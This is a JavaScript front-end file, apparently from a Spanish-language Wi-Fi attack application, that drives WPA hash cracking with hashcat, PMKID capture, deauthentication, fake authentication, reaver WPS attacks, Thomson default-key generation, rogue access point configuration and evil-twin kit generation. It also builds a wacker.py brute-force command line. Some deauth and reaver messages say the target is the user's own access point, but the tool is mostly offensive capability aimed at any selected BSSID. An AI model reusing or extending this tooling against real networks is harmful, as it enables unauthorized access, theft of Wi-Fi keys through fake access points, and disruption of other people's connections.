  try { await window.__invoke('crack_plan_cancel'); } catch {}
  return window.cancelCurrentAttack();
};

// Cierre específico del plan: mostrar resumen en la tarjeta ultra simple
listen('attack-completed', (event) => {
  try {
    const d = event.payload || event || {};
    if (d.id === 'crack_plan') {
      const out = $('ultra-plan-out');
      if (out) out.textContent = d.stdout || (d.success ? 'CRACKED' : 'Sin resultado');
      if (d.success) log('[plan] ¡Clave encontrada! (ver .cracked)', 'ok');
      else if (/Plan cancelado\./.test(String(d.stdout || ''))) log('[plan] Plan cancelado (no se completaron las etapas).', 'warn');
      else log('[plan] Plan terminado sin clave.', 'warn');
    }
  } catch {}
});


window.loadCrackAssets = async function () {
  try {
    const a = await window.__invoke('list_crack_assets');
    const ruleSel = $('crackx-rule');
    if (ruleSel) {
      ruleSel.innerHTML = '<option value="">(sin regla)</option>' +
        (a.rules || []).map(r => `<option value="${esc(r)}">${esc(r)}</option>`).join('');
    }
    const dl = $('crackx-wl-list');
    if (dl) {
      dl.innerHTML = (a.wordlists || []).map(w => `<option value="${esc(w)}">`).join('');
    }
    const hint = $('crackx-hint');
    if (hint) {
      const parts = [`hashcat: ${a.hashcat === 'no encontrado' ? 'NO encontrado' : 'OK'}`,
        `${(a.rules || []).length} reglas`, `${(a.wordlists || []).length} wordlists`];
      if (!a.rockyou) parts.push('⚠ sin rockyou.txt — máscara o combinator recomendados');
      hint.textContent = parts.join(' · ');
    }
    log(`Assets crack: ${(a.rules || []).length} reglas, ${(a.wordlists || []).length} wordlists.`, 'info');
  } catch (e) {
    log(`[list_crack_assets] ERROR: ${e}`, 'error');
  }
};

window.inspectHash = async function () {
  const f = valOrEmpty($('insp-hash').value);
  if (!f) { log('Especifica el archivo .22000 a inspeccionar.', 'warn'); return; }
  try {
    const s = await window.__invoke('inspect_hash', { hashPath: f });
    const out = `total=${s.total} · PMKID=${s.pmkid} · challenge=${s.challenge} · authorized=${s.authorized}\nESSID: ${(s.essids || []).join(', ') || '?'}`;
    const pre = $('insp-out');
    if (pre) pre.textContent = out;
    flowResult(out);
    log(`[inspect] ${f}: ${out.replace('\n', ' | ')}`, 'info');
  } catch (e) {
    log(`[inspect] ERROR: ${e}`, 'error');
  }
};

window.filterHash = async function () {
  const f = valOrEmpty($('insp-hash').value);
  const kind = $('insp-kind')?.value || 'pmkid';
  if (!f) { log('Especifica el archivo .22000 a filtrar.', 'warn'); return; }
  try {
    const r = await window.__invoke('filter_hash', { hashPath: f, kind });
    log(r.output, 'ok');
    const cx = $('crackx-hash');
    if (cx) cx.value = `${f}.${kind}`;
  } catch (e) {
    log(`[filter] ERROR: ${e}`, 'error');
  }
};

window.launchCustomCrack = async function () {
  const hash = valOrEmpty($('crackx-hash').value);
  const attack = parseInt($('crackx-mode')?.value || '0');
  const wl = valOrEmpty($('crackx-wordlist').value) || undefined;
  const rule = $('crackx-rule')?.value || undefined;
  const mask = valOrEmpty($('crackx-mask').value) || undefined;
  const sess = valOrEmpty($('crackx-session').value) || undefined;
  if (!hash) { log('Especifica el archivo .22000.', 'warn'); return; }
  if ((attack === 0 || attack === 1 || attack === 6 || attack === 7) && !wl) {
    log('Este modo necesita wordlist (¿sin rockyou? usa modo máscara).', 'warn'); return;
  }
  if ((attack === 3 || attack === 6 || attack === 7) && !mask) {
    log('Este modo necesita máscara (elige un preset).', 'warn'); return;
  }
  return invokeAttack('crack_custom', { hashFile: hash, attack, wordlist: wl, mask, rule, session: sess });
};

// ── Módulo WPA3 ─────────────────────────────────────────────────────────
window.useTargetForWpa3 = function () {
  const sel = $('attack-bssid');
  if (!sel?.value) { log('Selecciona un objetivo BSSID primero.', 'warn'); return; }
  const bssidInput = $('wpa3-bssid');
  if (bssidInput) bssidInput.value = sel.value;
  const opt = sel.options[sel.selectedIndex]?.text || '';
  const ssid = opt.split('·')[0]?.trim();
  const ssidInput = $('wpa3-ssid');
  if (ssid && ssidInput) ssidInput.value = ssid;
};

window.wpa3Audit = async function () {
  const bssid = valOrEmpty($('wpa3-bssid').value);
  if (!bssid) { log('Especifica el BSSID a auditar.', 'warn'); return; }
  try {
    const a = await window.__invoke('wpa3_audit', { bssid });
    const pre = $('wpa3-out');
    const txt = `${a.title}\n${a.detail}\nMFP: ${a.mfp}\nConfirmar: ${a.confirm_cmd_linux}\n${(a.next_steps || []).join('\n')}`;
    if (pre) pre.textContent = txt;
    flowResult(txt);
    log(`[wpa3] ${a.ssid} (${a.bssid}): ${a.title}`, 'info');
  } catch (e) {
    log(`[wpa3] ERROR: ${e}`, 'error');
  }
};

window.genRogueConf = async function () {
  const ssid = valOrEmpty($('wpa3-ssid').value);
  const ch = parseInt(valOrEmpty($('wpa3-chan').value) || '1');
  const iface = valOrEmpty($('wpa3-iface').value) || undefined;
  const out = valOrEmpty($('wpa3-confout').value) || undefined;
  if (!ssid) { log('Especifica el SSID a clonar.', 'warn'); return; }
  try {
    const r = await window.__invoke('gen_rogue_conf', { ssid, channel: ch, iface, outputPath: out });
    const pre = $('rogue-out');
    if (pre) pre.textContent = r.output;
    flowResult(r.output);
    log(`[rogue] .conf generado para "${ssid}" CH${ch}. Úsalo con hostapd-mana en Linux (WSL2).`, 'ok');
  } catch (e) {
    log(`[rogue] ERROR: ${e}`, 'error');
  }
};

window.fillWacker = function () {
  const bssid = valOrEmpty($('wpa3-bssid').value) || '<BSSID>';
  const opt = $('attack-bssid')?.options[$('attack-bssid')?.selectedIndex]?.text || '';
  const ssid = opt.split('·')[0]?.trim() || valOrEmpty($('wpa3-ssid').value) || '<SSID>';
  const wl = valOrEmpty($('wpa3-wl').value) || '<wordlist>';
  const iface = valOrEmpty($('wpa3-miface').value) || '<iface-managed>';
  const pre = $('wacker-out');
  const wtxt =
      '# En Linux (WSL2, adaptador en MANAGED mode, no monitor):\n' +
      '# git clone <repo-wacker> && revisa --help (los flags varían por versión)\n' +
      `python3 wacker.py --ssid "${ssid}" --bssid ${bssid} --wordlist ${wl} --interface ${iface}\n` +
      '# Lento (~1 intento/s, con rate-limit del AP) y ruidoso. Solo vs claves débiles.';
  if (pre) pre.textContent = wtxt;
  flowResult(wtxt);
};

// ── Evil Twin ───────────────────────────────────────────────────────────
window.useTargetForEvil = function () {
  const sel = $('attack-bssid');
  if (!sel?.value) { log('Selecciona un objetivo BSSID primero.', 'warn'); return; }
  const opt = sel.options[sel.selectedIndex]?.text || '';
  const ssid = opt.split('·')[0]?.trim();
  const ssidInput = $('et-ssid');
  if (ssid && ssidInput) ssidInput.value = ssid;
};

window.genEvilTwinKit = async function () {
  const ssid = valOrEmpty($('et-ssid').value);
  const ch = parseInt(valOrEmpty($('et-chan').value) || '1');
  const iface = valOrEmpty($('et-iface').value) || undefined;
  const gw = valOrEmpty($('et-gw').value) || undefined;
  const out = valOrEmpty($('et-outdir').value) || undefined;
  if (!ssid) { log('Especifica el SSID a clonar.', 'warn'); return; }
  try {
    const r = await window.__invoke('gen_eviltwin_kit', {
      ssid, channel: ch, ifaceAp: iface, gateway: gw, outputDir: out,
    });
    const pre = $('et-out');
    if (pre) pre.textContent = r.output;
    flowResult(r.output);
    log(`[eviltwin] kit generado para "${ssid}". Coloca el .22000 y sigue README.txt en Linux (WSL2).`, 'ok');
  } catch (e) {
    log(`[eviltwin] ERROR: ${e}`, 'error');
  }
};

window.verifyCandidate = async function () {
  const hash = valOrEmpty($('et-hash').value);
  const pass = $('et-pass')?.value || '';
  if (!hash) { log('Especifica el archivo .22000.', 'warn'); return; }
  if (!pass) { log('Escribe la clave candidata.', 'warn'); return; }
  try {
    const r = await window.__invoke('verify_candidate', { hashFile: hash, password: pass });
    log(r.success ? `✅ ${r.output}` : `❌ ${r.output || r.stderr}`, r.success ? 'ok' : 'warn');
    $('et-pass').value = '';
  } catch (e) {
    log(`[verify] ERROR: ${e}`, 'error');
  }
};

// ── Acceso: conectar + keygen ─────────────────────────────────────────────
function fillFromTarget(ssidInputId) {
  const sel = $('attack-bssid');
  if (!sel?.value) { log('Selecciona un objetivo BSSID primero.', 'warn'); return null; }
  const opt = sel.options[sel.selectedIndex]?.text || '';
  const ssid = opt.split('·')[0]?.trim();
  if (ssid) {
    const el = $(ssidInputId);
    if (el) el.value = ssid;
  }
  return { bssid: sel.value, ssid };
}

window.useTargetForConnect = function () {
  fillFromTarget('conn-ssid');
};

window.useTargetForKeygen = function () {
  const t = fillFromTarget('keygen-ssid');
  const kb = $('keygen-bssid');
  if (t && kb) kb.value = t.bssid;
};

window.wifiConnect = async function () {
  const ssid = valOrEmpty($('conn-ssid').value);
  const pass = $('conn-pass')?.value || '';
  if (!ssid || !pass) { log('SSID y clave requeridos.', 'warn'); return; }
  try {
    const r = await window.__invoke('wifi_connect', { ssid, password: pass });
    log(r.success ? `✅ ${r.output}` : `⚠️ ${r.output}\n${r.stderr}`, r.success ? 'ok' : 'warn');
    $('conn-pass').value = '';
  } catch (e) {
    log(`[connect] ERROR: ${e}`, 'error');
  }
};

window.wifiDisconnect = async function () {
  try {
    const r = await window.__invoke('wifi_disconnect');
    log(r.output || r.stderr, r.success ? 'ok' : 'warn');
  } catch (e) {
    log(`[disconnect] ERROR: ${e}`, 'error');
  }
};

window.keygenDetect = async function () {
  const ssid = valOrEmpty($('keygen-ssid').value);
  if (!ssid) { log('Especifica el SSID.', 'warn'); return; }
  try {
    const r = await window.__invoke('keygen_detect', { ssid });
    const pre = $('keygen-out');
    if (pre) pre.textContent = r.output || r.stderr;
    flowResult(r.output || r.stderr);
  } catch (e) {
    log(`[keygen] ERROR: ${e}`, 'error');
  }
};

window.keygenRun = async function () {
  const ssid = valOrEmpty($('keygen-ssid').value);
  const bssid = valOrEmpty($('keygen-bssid').value);
  if (!ssid || !bssid) { log('SSID y BSSID requeridos.', 'warn'); return; }
  try {
    // Thomson → búsqueda SHA1 completa con límite configurable (thomson_run).
    const det = await window.__invoke('keygen_detect', { ssid });
    if (det.success && /thomson/i.test(det.output || '')) {
      const maxRaw = parseInt(valOrEmpty($('keygen-max').value));
      const maxKeys = (maxRaw >= 1 && maxRaw <= 50) ? maxRaw : 5;
      log(`Thomson detectado: búsqueda completa (máx. ${maxKeys} claves)…`, 'info');
      return invokeAttack('thomson_run', { ssid, bssid, maxKeys });
    }
    const r = await window.__invoke('keygen_run', { ssid, bssid });
    const pre = $('keygen-out');
    if (pre) pre.textContent = r.success ? r.output : r.stderr;
    flowResult(r.success ? r.output : r.stderr);
    log(r.success ? '[keygen] candidatos generados.' : `[keygen] ${r.stderr}`, r.success ? 'ok' : 'warn');
  } catch (e) {
    log(`[keygen] ERROR: ${e}`, 'error');
  }
};

// ── Background attack state ──────────────────────────────────────────────
let currentAttackId = null;

window.cancelCurrentAttack = async function () {
  window._autoStop = true; // si hay un auto-attack en curso, la secuencia se detiene
  if (!currentAttackId) {
    log('No hay ataque en ejecución para cancelar.', 'warn');
    return;
  }
  const id = currentAttackId;
  // FIX 2026-11-28: 'simple_attack'/'ia_attack' son ORQUESTADORES de JS, no
  // procesos en running_attacks. Llamar a cancel_attack con ese ID daba siempre
  // "No se encontró ataque activo" y, además, el pipeline no se paraba porque
  // sólo se marcaba _autoStop. Marcamos _simpleStop (lo comprueba simpleAttack
  // entre pasos) y NO invocamos cancel_attack con un ID inexistente.
  if (id === 'simple_attack' || id === 'ia_attack') {
    window._simpleStop = true;
    window._autoStop = true;
    log(`⏹ Detención de '${id}' solicitada: el pipeline se parará al terminar el paso actual.`, 'warn');
    return;
  }
  log(`Cancelando ataque '${id}'…`, 'warn');
  try {
    const result = await window.__invoke('cancel_attack', { attackId: id });
    log(result.success ? `✅ ${result.output}` : `⚠️ ${result.output}`, result.success ? 'ok' : 'warn');
  } catch (err) {
    log(`Error al cancelar: ${err}`, 'error');
  }
};

window.injectionTest = async function () {
  const iface = valOrEmpty($('injtest-iface').value) || '';
  log(`>>> Injection test en ${iface || '(interfaz requerida)'}…`, 'info');
  return invokeAttack('injection_test', { iface: iface || undefined });
};

window.doFakeauth = async function () {
  const bssid = valOrEmpty($('fakeauth-bssid').value);
  const mac   = valOrEmpty($('fakeauth-mac').value) || undefined;
  const iface = valOrEmpty($('fakeauth-iface').value) || '';
  if (!bssid) { log('Especifica el BSSID del AP objetivo.', 'warn'); return; }
  log(`Fakeauth: AP=${bssid} mac=${mac || 'interfaz'} iface=${iface || '(requerida)'}`, 'warn');
  showProgress(true);
  return invokeAttack('fakeauth_inject', { bssid, sourceMac: mac, iface });
};

// ── Progress bar support ──────────────────────────────────────────────────────
const progressContainer = document.getElementById('progress-container');
const progressBar = document.getElementById('progress-bar');

// Visibilidad del panel verbose (declarado antes de showProgress, que la lee).
let liveVisible = true;

function showProgress(show = true) {
  // El panel verbose vive SIEMPRE visible en el tab Atacar (fusión con
  // Consola): show() resetea barra+live; hide() solo deja la barra a 0.
  // Nunca se oculta el contenedor: ocultar la salida era el "no verbose".
  if (show && progressContainer) progressContainer.style.display = 'block';
  if (show) {
    // Reset del panel verbose al iniciar un ataque, respetando si el usuario lo
    // plegó. Antes nadie mostraba #live-cv (tenía display:none inline), así que
    // la «salida en vivo» era una zona invisible de la UI.
    _liveBuf = '';
    const cv = $('live-cv');
    if (cv) {
      cv.style.display = liveVisible ? 'block' : 'none';
      cv.textContent = '─ Salida en tiempo real (stdout/stderr del ataque) ─';
    }
  } else if (progressBar) {
    progressBar.style.width = '0%';
    progressBar.textContent = 'listo';
  }
}

function updateProgress(percent, text) {
  if (progressBar) {
    progressBar.style.width = `${Math.min(100, Math.max(0, percent))}%`;
    progressBar.textContent = text || `${percent}%`;
  }
}

// ── Salida verbose en tiempo real (panel live bajo la barra de progreso) ──
window.toggleLive = function () {
  liveVisible = !liveVisible;
  const cv = $('live-cv');
  const btn = $('live-toggle');
  if (cv) cv.style.display = liveVisible ? 'block' : 'none';
  if (btn) btn.innerHTML = liveVisible ? '&#x1F4FA; Ocultar verbose' : '&#x1F4FA; Verbose oculto (clic para ver)';
  if (liveVisible) _flushLive(); // vuelca lo acumulado mientras estaba plegado
};

// Limpia el panel de salida viva (antes el botón solo vaciaba el DOM y el buffer
// pendiente se volcaba en el siguiente evento, así que «Limpiar» parecía no hacer nada).
window.clearLive = function () {
  _liveBuf = '';
  const cv = $('live-cv');
  if (cv) cv.textContent = '─ Salida en tiempo real (stdout/stderr del ataque) ─';
};
window.copyLive = function () {
  const cv = $('live-cv');
  const txt = cv ? cv.textContent : '';
  navigator.clipboard.writeText(txt).then(() => log('[consola] Copiado stdout+stderr (' + txt.length + ' chars)', 'ok'))
    .catch(e => log('[consola] Error al copiar: ' + e, 'error'));
};

// El panel live recibe un evento por línea de stdout/stderr: se acumula el
// texto y se vuelca en un solo frame (un append + un scroll por ráfaga).
function _flushLive() {
  _liveFlushQueued = false;
  const cv = $('live-cv');
  if (!cv || !_liveBuf) return;
  // Panel no visible (otro tab, o verbose plegado): cero trabajo de layout. El
  // texto se acumula acotado y se vuelca al volver al tab (showTab lo fuerza).
  const panelVisible = cv.style.display !== 'none'
    && $('tab-attack')?.classList.contains('active');
  if (!panelVisible) {
    if (_liveBuf.length > 32768) _liveBuf = _liveBuf.slice(-32768);
    return;
  }
  const span = document.createElement('span');
  span.style.color = _liveColor;
  span.textContent = _liveBuf;
  _liveBuf = '';
  cv.appendChild(span);
  // Cap de contenido: conserva los últimos ~2000 nodos para no crecer sin fin.
  while (cv.childNodes.length > 2000) cv.removeChild(cv.firstChild);
  queueScroll(cv);
}
function liveAppend(txt, level) {
  if (!txt) return;
  // Colorea por nivel: stderr/negativo en rojo suave, stdout normal.
  // Si cambia el nivel a mitad de ráfaga, vuelca lo acumulado primero.
  const color = level === 'stderr' ? '#f07178' : '#b8b8d0';
  if (_liveBuf && _liveColor !== color) _flushLive();
  _liveColor = color;
  _liveBuf += txt.endsWith('\n') ? txt : txt + '\n';
  // Evita un nodo DOM gigante: vuelca cada ~32 KB.
  if (_liveBuf.length > 32768) { _flushLive(); return; }
  if (_liveFlushQueued) return;
  _liveFlushQueued = true;
  _scheduleFlush(_flushLive);
}

// Listen for attack progress events (streaming en tiempo real).
// Acepta dos orígenes: ataques en background (id = currentAttackId) y comandos
// síncronos (run_bin emite con id="sync" — se muestra si no hay bg en curso,
// para no mezclar salidas de un ataque bg y un síncrono simultáneos).
//
// RENDIMIENTO: los eventos llegan a ráfagas; procesarlos uno a uno (log + live +
// includes) saturaba el hilo de UI justo cuando el ataque está en marcha —síntoma
// real: «voy a Consola y ya no vuelvo»—. Ahora se encolan y se vuelcan UNA vez
// por frame, con techo de eventos por frame y de cola.
// VERBOSE REAL: los eventos se encolan y se vuelcan por frame sin descartar
// nada (antes se tiraban con "omitidos en la consola"). Techo alto por frame
// para no congelar el hilo UI en ráfagas; el resto espera su frame.
const EVT_MAX_PER_FRAME = 2000;
const EVT_QUEUE_CAP = 20000;
const _evtQueue = [];
let _evtFlushQueued = false;

function _flushEvents() {
  _evtFlushQueued = false;
  if (!_evtQueue.length) return;
  const batch = _evtQueue.splice(0, EVT_MAX_PER_FRAME);
  let last = '';
  for (const p of batch) {
    log(p.data, p.type === 'stderr' ? 'warn' : 'output');
    liveAppend(p.data, p.type);
    last = p.data;
  }
  const low = last.toLowerCase();
  if (low.includes('received')) updateProgress(25, 'Recibiendo... 25%');
  if (low.includes('pmkid')) updateProgress(50, 'PMKID encontrado! 50%');
  if (low.includes('beacon')) updateProgress(75, 'Procesando beacons... 75%');
  // E0-11: PROGRESS del rt3070_sniff → barra real (frames + KB en vivo cada 10 s).
  const mp = last.match(/PROGRESS t=(\d+)s\/(\d+)s frames=(\d+) pcap=(\d+)B/);
  if (mp) {
    const pct = Math.min(99, Math.round(((+mp[1]) / Math.max(1, +mp[2])) * 100));
    updateProgress(pct, `${mp[3]} frames · ${Math.round(+mp[4] / 1024)} KB · ${mp[1]}/${mp[2]}s`);
  }
}

// Etapas del plan de crack: porcentaje real + etiqueta + tiempo transcurrido.
listen('attack-stage', (event) => {
  try {
    const d = event.payload || {};
    if (d.id && currentAttackId && d.id !== currentAttackId) return;
    if (typeof d.elapsed === 'number') _attackStartTs = Date.now() - d.elapsed * 1000;
    _attackHasRealProgress = true;
    const txt = 'Etapa ' + d.index + '/' + d.total + ': ' + (d.label || 'crackeando…');
    updateProgress(Math.min(95, Math.round((d.index / Math.max(1, d.total)) * 100)), txt);
    const st = $('simple-stage'); if (st) st.textContent = txt;
    const lbl = $('attack-status-label'); if (lbl) lbl.textContent = txt + ' · ⏱ ' + fmtElapsed(Date.now() - _attackStartTs);
    // M-10: una etapa larga de hashcat no debe soltar el lock; mientras haya
    // señales reales del backend se rearma el watchdog.
    if (_attackBusy) armAttackWatchdog();
  } catch {}
});

listen('attack-progress', (event) => {
  const { id, type, data } = event.payload;
  if (type !== 'stdout' && type !== 'stderr') return;
  const isSync = id === 'sync' && !currentAttackId;
  const orchAllow = window._simpleOrchestrating && (id === 'crack_plan' || id === 'simple_attack');
  if (id !== currentAttackId && !isSync && !orchAllow) return;
  // M-10: rearmar mientras hashcat siga emitiendo salida (etapas de 10-30 min
  // liberaban el lock a los 10 min aunque el proceso seguía corriendo).
  if (_attackBusy && (id === 'crack_plan' || id === 'simple_attack')) armAttackWatchdog();
  if (isSync) {
    // Solo la primera vez: showProgress(true) reinicia el panel de salida viva.
    const pc = $('progress-container');
    if (pc && pc.style.display === 'none') showProgress(true);
  }
  _evtQueue.push({ type, data });
  // Techo de seguridad: si el ataque inunda más allá de lo razonable se
  // conserva lo último (el historial completo ya quedó en #cv vía log()).
  if (_evtQueue.length > EVT_QUEUE_CAP) {
    _evtQueue.splice(0, _evtQueue.length - EVT_QUEUE_CAP);
  }
  if (!_evtFlushQueued) {
    _evtFlushQueued = true;
    _scheduleFlush(_flushEvents);
  }
});

listen('attack-started', (event) => {
  const { id, cmdline } = event.payload;
  // Los ataques bg emiten attack-started: activa el lock (por si el flujo no
  // pasó por invokeAttack) y muestra la línea de comando exacta.
  if (window._simpleOrchestrating && id === 'crack_plan') {
    // Durante orquestación simple permitimos el sub-paso bg para progreso.
    setAttackRunning(true, cmdline || 'Plan de contraseñas en curso…');
    if (cmdline) log(`$ ${cmdline}`, 'info');
    return;
  }
  if (id && currentAttackId && id !== currentAttackId) return;
  currentAttackId = id || currentAttackId;
  setAttackRunning(true, cmdline || 'Ataque en curso…');
  if (cmdline) log(`$ ${cmdline}`, 'info');
});

listen('attack-completed', (event) => {
  const { id } = event.payload || event || {};
  if (window._simpleOrchestrating && id === 'crack_plan') {
    // El orquestador simple espera este evento y gestiona el cierre.
    if (currentAttackId === 'crack_plan') currentAttackId = null;
    return;
  }
  if (id === currentAttackId) {
    showProgress(false);
    setAttackRunning(false);
    currentAttackId = null;
  }
});

listen('attack-error', (event) => {
  const { id, error } = event.payload;
  if (id === currentAttackId) {
    showProgress(false);
    setAttackRunning(false);
    log(`Error ataque: ${error}`, 'error');
    currentAttackId = null;
  }
});

// ── Puente WSL2 (Linux) ──────────────────────────────
window.wslBusid = function () {
  const el = document.getElementById('wsl-busid');
  return (el && el.value || '1-5').trim();
};
window.doWslAttach = async function () {
  const status = document.getElementById('wsl-status');
  if (status) status.textContent = 'Estado: attach…';
  log(`Moviendo USB ${window.wslBusid()} a WSL2…`, 'info');
  try {
    const r = await window.__invoke('wsl_attach', { busid: window.wslBusid() });
    log(`[${r.success ? 'OK' : 'ERROR'}] ${r.message}`, r.success ? 'ok' : 'error');
    if (r.stdout) log(r.stdout, 'info');
    if (!r.success && r.stderr) log(r.stderr, 'warn');
    if (status) status.textContent = r.success ? 'Estado: ✅ WSL2 (USB attach)' : 'Estado: ❌ attach fallido';
  } catch (err) { log(`[wsl_attach] FATAL: ${err}`, 'error'); if (status) status.textContent = 'Estado: ❌ error'; }
};
window.doWslDetach = async function () {
  const status = document.getElementById('wsl-status');
  if (status) status.textContent = 'Estado: detach…';
  log(`Devolviendo USB ${window.wslBusid()} a Windows…`, 'info');
  try {
    const r = await window.__invoke('wsl_detach', { busid: window.wslBusid() });
    log(`[${r.success ? 'OK' : 'ERROR'}] ${r.message}`, r.success ? 'ok' : 'error');
    if (r.stdout) log(r.stdout, 'info');
    if (!r.success && r.stderr) log(r.stderr, 'warn');
    if (status) status.textContent = r.success ? 'Estado: 🔒 Windows (USB devuelto)' : 'Estado: ❌ detach fallido';
  } catch (err) { log(`[wsl_detach] FATAL: ${err}`, 'error'); if (status) status.textContent = 'Estado: ❌ error'; }
};
window.doWslExec = async function () {
  const el = document.getElementById('wsl-cmd');
  const raw = (el && el.value || 'echo ok').trim() || 'echo ok';
  const parts = raw.split(/\s+/);
  const command = parts[0];
  const args = parts.slice(1);
  log(`>>> WSL2: ${raw}`, 'info');
  try {
    const r = await window.__invoke('wsl_exec', { command, args });
    if (r.stdout) log(r.stdout, 'ok');
    if (r.stderr) log(r.stderr, r.success ? 'info' : 'warn');
    log(`[${r.success ? 'OK' : 'ERROR'}] ${r.message}`, r.success ? 'ok' : 'error');
  } catch (err) { log(`[wsl_exec] FATAL: ${err}`, 'error'); }
};
window.wslTarget = function () {
  const b = document.getElementById('wsl-bssid');
  const c = document.getElementById('wsl-chan');
  return {
    bssid: (b && b.value || '').trim(),
    channel: c && parseInt(c.value) ? parseInt(c.value) : 11
  };
};
window.wslShow = async function (tag, p) {
  try {
    const r = await p;
    if (r.stdout) log(r.stdout, 'ok');
    if (r.stderr) log(r.stderr, r.success ? 'info' : 'warn');
    log(`[${tag} ${r.success ? 'OK' : 'ERROR'}] ${r.message}`, r.success ? 'ok' : 'error');
  } catch (err) { log(`[${tag}] FATAL: ${err}`, 'error'); }
};
// ── WSL streams en vivo (verbose real de WSL2 en el panel) ─────────────
// Igual que invokeAttack pero con los comandos wsl_*_stream que emiten
// attack-progress desde dentro de WSL2: la salida de hcxdumptool/airodump/
// aireplay se ve EN VIVO en el panel del tab Ataque.
async function invokeWslStream(cmd, args) {
  if (attackIsBusy()) { log(`⚠️ Ya hay un ataque en curso; deténlo antes.`, 'warn'); return false; }
  log(`>>> WSL2 (streaming): ${cmd} ${JSON.stringify(args)}`, 'info');
  setAttackRunning(true, 'WSL2: ' + cmd.replace('wsl_', '').replace('_stream', '') + ' en curso…');
  showProgress(true);
  currentAttackId = cmd; // el id real que registra el backend (cancel_attack lo encuentra)
  const t0 = performance.now();
  try {
    const r = await window.__invoke(cmd, args);
    const ms = Math.round(performance.now() - t0);
    // El verbose ya llegó en vivo vía attack-progress; aquí solo el cierre.
    if (r?.stderr) log(`[WSL2 stderr] ${r.stderr}`, 'warn');
    log(r?.success ? `✅ WSL2 terminó OK (${ms} ms)` : `⚠️ WSL2 finalizó (exit=${r?.exit_code ?? '?'}) en ${ms} ms`, r?.success ? 'ok' : 'warn');
    return !!r?.success;
  } catch (err) {
    log(`[FATAL ${cmd}] ${err}`, 'error');
    return false;
  } finally {
    currentAttackId = null;
    showProgress(false);
    setAttackRunning(false);
  }
}

window.wslStreamPmkid = function () {
  const ch = selectedChannel();
  return invokeWslStream('wsl_pmkid_stream', { iface: 'wlan0', channel: ch, durationSecs: 60 });
};
window.wslStreamAirodump = function () {
  const ch = selectedChannel();
  return invokeWslStream('wsl_airodump_stream', { iface: 'wlan0', channel: ch, durationSecs: 30 });
};
window.wslStreamDeauth = function () {
  const bssid = getSelectedBssid(); if (!bssid) return;
  return invokeWslStream('wsl_deauth_stream', { iface: 'wlan0', bssid, count: 10, channel: selectedChannel() });
};

window.doWslHealth = async function () {
  const line = document.getElementById('wsl-health-line');
  if (line) line.textContent = 'Estado WSL2: verificando (6-15s, incluye probe RX)…';
  log('>>> Salud del puente WSL2 (distro + wlan0 + monitor + RX 6s)…', 'info');
  try {
    const r = await window.__invoke('wsl_health', { iface: 'wlan0' });
    // El informe viene línea a línea en stdout: cada paso con su veredicto.
    if (r.stdout) r.stdout.split('\n').filter(Boolean).forEach(l => log(l, l.includes('OK') || l.includes('VIVA') ? 'ok' : 'warn'));
    log(`[${r.success ? 'OK' : 'FALLO'}] ${r.message}`, r.success ? 'ok' : 'warn');
    if (line) {
      line.textContent = 'Estado WSL2: ' + (r.success ? '✅ RF OPERATIVA — puedes atacar' : '❌ con fallos (ver consola)');
      line.style.color = r.success ? 'var(--green)' : 'var(--red)';
    }
  } catch (err) {
    log(`[wsl_health] FATAL: ${err}`, 'error');
    if (line) { line.textContent = 'Estado WSL2: error inesperado (' + err + ')'; line.style.color = 'var(--red)'; }
  }
};
window.doWslPmkid = async function () {
  const t = window.wslTarget();
  log(`>>> WSL2: PMKID ${t.channel} 60s…`, 'info');
  await window.wslShow('pmkid', window.__invoke('wsl_pmkid_capture', { iface: 'wlan0', channel: t.channel, durationSecs: 60 }));
};
window.doWslAirodump = async function () {
  const t = window.wslTarget();
  log(`>>> WSL2: airodump ${t.channel} 20s…`, 'info');
  await window.wslShow('airodump', window.__invoke('wsl_airodump', { iface: 'wlan0', channel: t.channel, durationSecs: 20 }));
};
window.doWslWash = async function () {
  const t = window.wslTarget();
  log(`>>> WSL2: wash ${t.channel} 20s…`, 'info');
  await window.wslShow('wash', window.__invoke('wsl_wash', { iface: 'wlan0', channel: t.channel, durationSecs: 20 }));
};
window.doWslDeauth = async function () {
  const t = window.wslTarget();
  if (!t.bssid) { log('Deauth cancelada: escribe el BSSID de TU ap.', 'warn'); return; }
  log(`>>> WSL2: deauth x10 a ${t.bssid} (AP propio)…`, 'info');
  await window.wslShow('deauth', window.__invoke('wsl_deauth', { iface: 'wlan0', bssid: t.bssid, count: 10, channel: t.channel }));
};
window.doWslReaver = async function () {
  const t = window.wslTarget();
  if (!t.bssid) { log('Reaver cancelado: escribe el BSSID de TU ap.', 'warn'); return; }
  log(`>>> Linux: reaver 60s contra ${t.bssid} (AP propio)…`, 'info');
  try {
    const r = await window.__invoke('linux_reaver', { bssid: t.bssid, channel: t.channel, pin: null, pixie: false, seconds: 60 });
    if (r && r.output) log(r.output, 'ok');
    if (r && r.message) log('[linux] ' + r.message, r.success ? 'ok' : 'warn');
    renderWpsResult((r && r.output) || '');
  } catch (e) { log('[linux] reaver FATAL: ' + e, 'error'); }
};
window.doWslKill = async function () {
  log('>>> WSL2: pkill -INT (hcxdumptool|airodump-ng|wash|aireplay-ng|reaver)…', 'info');
  for (const p of ['hcxdumptool', 'airodump-ng', 'wash', 'aireplay-ng', 'reaver']) {
    await window.wslShow('kill', window.__invoke('wsl_kill', { pattern: p }));
  }
};

// ── Veredicto de hardware (RT3070: informativo, sin bloqueos) ─────────────
// Al abrir el tab Ataque mide (check_injection_capability) si el adaptador
// inyecta y lo muestra en #hw-cap-line. NADA se bloquea: los botones siguen
// lanzables y el pipeline pasivo sigue siendo el camino principal.
window.applyHardwareGates = async function () {
  if (window._hwGatesDone) return;
  window._hwGatesDone = true;
  const line = $('hw-cap-line');
  let chip = '?', guid = null, supported = false, msg = '';
  let rt73 = null, rt3070 = null;
  try {
    const rep = await window.__invoke('detect_adapters');
    const ads = rep?.adapters || [];
    // Roles duales: RT73 → monitor/captura pasiva; RT3070 → TX/RX crudo (WinUSB)
    rt73 = ads.find(a => /RT73|2573/i.test((a.chipset_key||'')+' '+(a.chipset||'')+' '+(a.name||'')));
    rt3070 = ads.find(a => /RT3070|3070/i.test((a.chipset_key||'')+' '+(a.chipset||'')+' '+(a.name||'')));
    if (rt73) { window._rt73Guid = rt73.guid; window._rt73Name = rt73.name || rt73.chipset; }
    if (rt3070) { window._rt3070Guid = rt3070.guid; window._rt3070Name = rt3070.name || rt3070.chipset; }
    const cap = ads.find(a => a.monitor_capable) || ads[0];
    if (cap) { chip = cap.chipset || cap.name || '?'; guid = cap.guid || null; }
    if (rt73 && rt3070) {
      msg = 'Dual: RT73 (monitor/captura) + RT3070 (TX/RX crudo).';
    }
  } catch (e) { msg = 'detect_adapters falló: ' + e; }
  try {
